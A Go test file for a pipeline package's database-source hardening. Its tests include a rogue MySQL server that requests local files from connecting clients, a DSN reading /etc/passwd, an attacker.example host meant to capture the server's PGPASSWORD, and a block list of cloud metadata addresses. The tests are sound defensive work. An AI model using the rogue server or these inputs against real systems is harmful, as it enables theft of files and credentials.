package pipelines

import (
	"context"
	"encoding/binary"
	"io"
	"net"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// rogueMySQL answers every query with "send me this file" and returns what
// the client sent back.
func rogueMySQL(t *testing.T, file string) (addr string, leaked <-chan []byte) {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ln.Close() })
	out := make(chan []byte, 1)
	go func() {
		c, err := ln.Accept()
		if err != nil {
			return
		}
		defer c.Close()
		_ = c.SetDeadline(time.Now().Add(5 * time.Second))
		write := func(seq byte, p []byte) {
			h := make([]byte, 4, 4+len(p))
			binary.LittleEndian.PutUint32(h, uint32(len(p)))
			h[3] = seq
			_, _ = c.Write(append(h, p...))
		}
		read := func() (byte, []byte, error) {
			h := make([]byte, 4)
			if _, err := io.ReadFull(c, h); err != nil {
				return 0, nil, err
			}
			p := make([]byte, int(h[0])|int(h[1])<<8|int(h[2])<<16)
			_, err := io.ReadFull(c, p)
			return h[3], p, err
		}
		g := []byte{10}
		g = append(g, "8.0.0\x00"...)
		g = append(g, 1, 0, 0, 0)
		g = append(g, "12345678\x00"...)
		g = append(g, 0xff, 0xf7, 33, 2, 0, 0x08, 0x00, 21) // no SSL, plugin auth
		g = append(g, make([]byte, 10)...)
		g = append(g, "123456789012\x00"...)
		g = append(g, "mysql_native_password\x00"...)
		write(0, g)
		seq, _, err := read()
		if err != nil {
			return
		}
		ok := []byte{0, 0, 0, 2, 0, 0, 0}
		write(seq+1, ok)
		for {
			seq, p, err := read()
			if err != nil || len(p) == 0 {
				return
			}
			if p[0] != 3 { // not COM_QUERY
				write(seq+1, ok)
				continue
			}
			write(seq+1, append([]byte{0xfb}, file...))
			_, data, err := read()
			if err != nil {
				return
			}
			select {
			case out <- data:
			default:
			}
			return
		}
	}()
	return ln.Addr().String(), out
}

func TestMySQLSourceNeverSendsLocalFiles(t *testing.T) {
	secret := filepath.Join(t.TempDir(), "secret")
	if err := os.WriteFile(secret, []byte("TOPSECRET"), 0o600); err != nil {
		t.Fatal(err)
	}
	addr, leaked := rogueMySQL(t, secret)
	db, err := openSourceDB("mysql", "u:p@tcp("+addr+")/db?allowAllFiles=true")
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	rows, err := db.QueryContext(ctx, "SELECT 1")
	if err == nil {
		rows.Close()
		t.Error("the query against the rogue server succeeded")
	}
	select {
	case data := <-leaked:
		if len(data) != 0 {
			t.Fatalf("the client sent %q", data)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("the rogue server never got to ask for the file, so this proves nothing")
	}
}

func TestSourceConnectionStringsAreLimited(t *testing.T) {
	for _, c := range []struct{ kind, dsn string }{
		{"mysql", "u:hunter2@unix(/tmp/mysql.sock)/db"},
		{"mysql", "u:hunter2@tcp(h:3306"},
		{"postgres", "postgres://u@h/db?passfile=/etc/passwd"},
		{"postgres", "postgres://u:hunter2@h:bad/db"},
		{"oracle", "hunter2"},
	} {
		db, err := openSourceDB(c.kind, c.dsn)
		if err == nil {
			db.Close()
			t.Errorf("%s %s was accepted", c.kind, c.dsn)
			continue
		}
		if strings.Contains(err.Error(), "hunter2") {
			t.Errorf("the error repeats the password: %v", err)
		}
	}

	t.Setenv("PGPASSWORD", "server-own-password")
	if db, err := openSourceDB("postgres", "postgres://u@attacker.example/db"); err == nil {
		db.Close()
		t.Error("the server's own PGPASSWORD would go to a host from a pipeline")
	}

	// A Unix socket is refused when dialing.
	t.Setenv("PGPASSWORD", "")
	db, err := openSourceDB("postgres", "host=/tmp user=u password=p dbname=d sslmode=disable")
	if err == nil {
		defer db.Close()
		if err = db.Ping(); err == nil || !strings.Contains(err.Error(), "TCP only") {
			t.Errorf("unix socket: %v", err)
		}
	}
}

func TestSourceDialRefusesMetadataAddresses(t *testing.T) {
	for addr, refused := range map[string]bool{
		"169.254.169.254:80": true, "[::ffff:169.254.169.254]:80": true, "[fd00:ec2::254]:80": true,
		"100.100.100.200:80": true, "0.0.0.0:80": true, "[::]:80": true, "224.0.0.1:80": true, "[fe80::1]:80": true,
		"10.0.0.5:3306": false, "127.0.0.1:5432": false, "203.0.113.9:9092": false,
	} {
		if got := sourceDialControl("tcp", addr, nil) != nil; got != refused {
			t.Errorf("%s refused = %v, want %v", addr, got, refused)
		}
	}
}

func TestWebhookRecordLimit(t *testing.T) {
	rec := `{"a":1}`
	many := webhookMaxRecords + 1
	for name, body := range map[string]string{
		"array":  "[" + strings.Repeat(rec+",", many-1) + rec + "]",
		"ndjson": strings.Repeat(rec+"\n", many),
	} {
		if _, err := parseWebhookBody([]byte(body), "application/json"); err != errTooManyRecords {
			t.Errorf("%s of %d records: %v", name, many, err)
		}
	}
	for _, body := range []string{`[{"a":1}`, `[{"a":1}] x`, `[{"a":1},]`, `[1]`} {
		if _, err := parseWebhookBody([]byte(body), "application/json"); err == nil {
			t.Errorf("%s was accepted", body)
		}
	}
}

func TestCertificateFilesAreRecognised(t *testing.T) {
	t.Setenv("PGSSLROOTCERT", "/etc/server-own.pem")
	for dsn, want := range map[string]bool{
		"postgres://u:p@h/db":                                  false,
		"postgres://u:p@h/db?sslmode=verify-full":              false,
		"postgres://u:p@h/db?sslrootcert=system":               false,
		"postgres://u:p@h/db?sslrootcert=/etc/ca.pem":          true,
		"postgres://u:p@h/db?sslcert=/x.crt&sslkey=/x.key":     true,
		"host=h user=u password=p dbname=d sslkey='/root/key'": true,
		SecretMask: false,
	} {
		if got := ReadsCertificateFiles("source_database", map[string]interface{}{"db_type": "postgres", "connection_string": dsn}); got != want {
			t.Errorf("%s = %v, want %v", dsn, got, want)
		}
	}
}
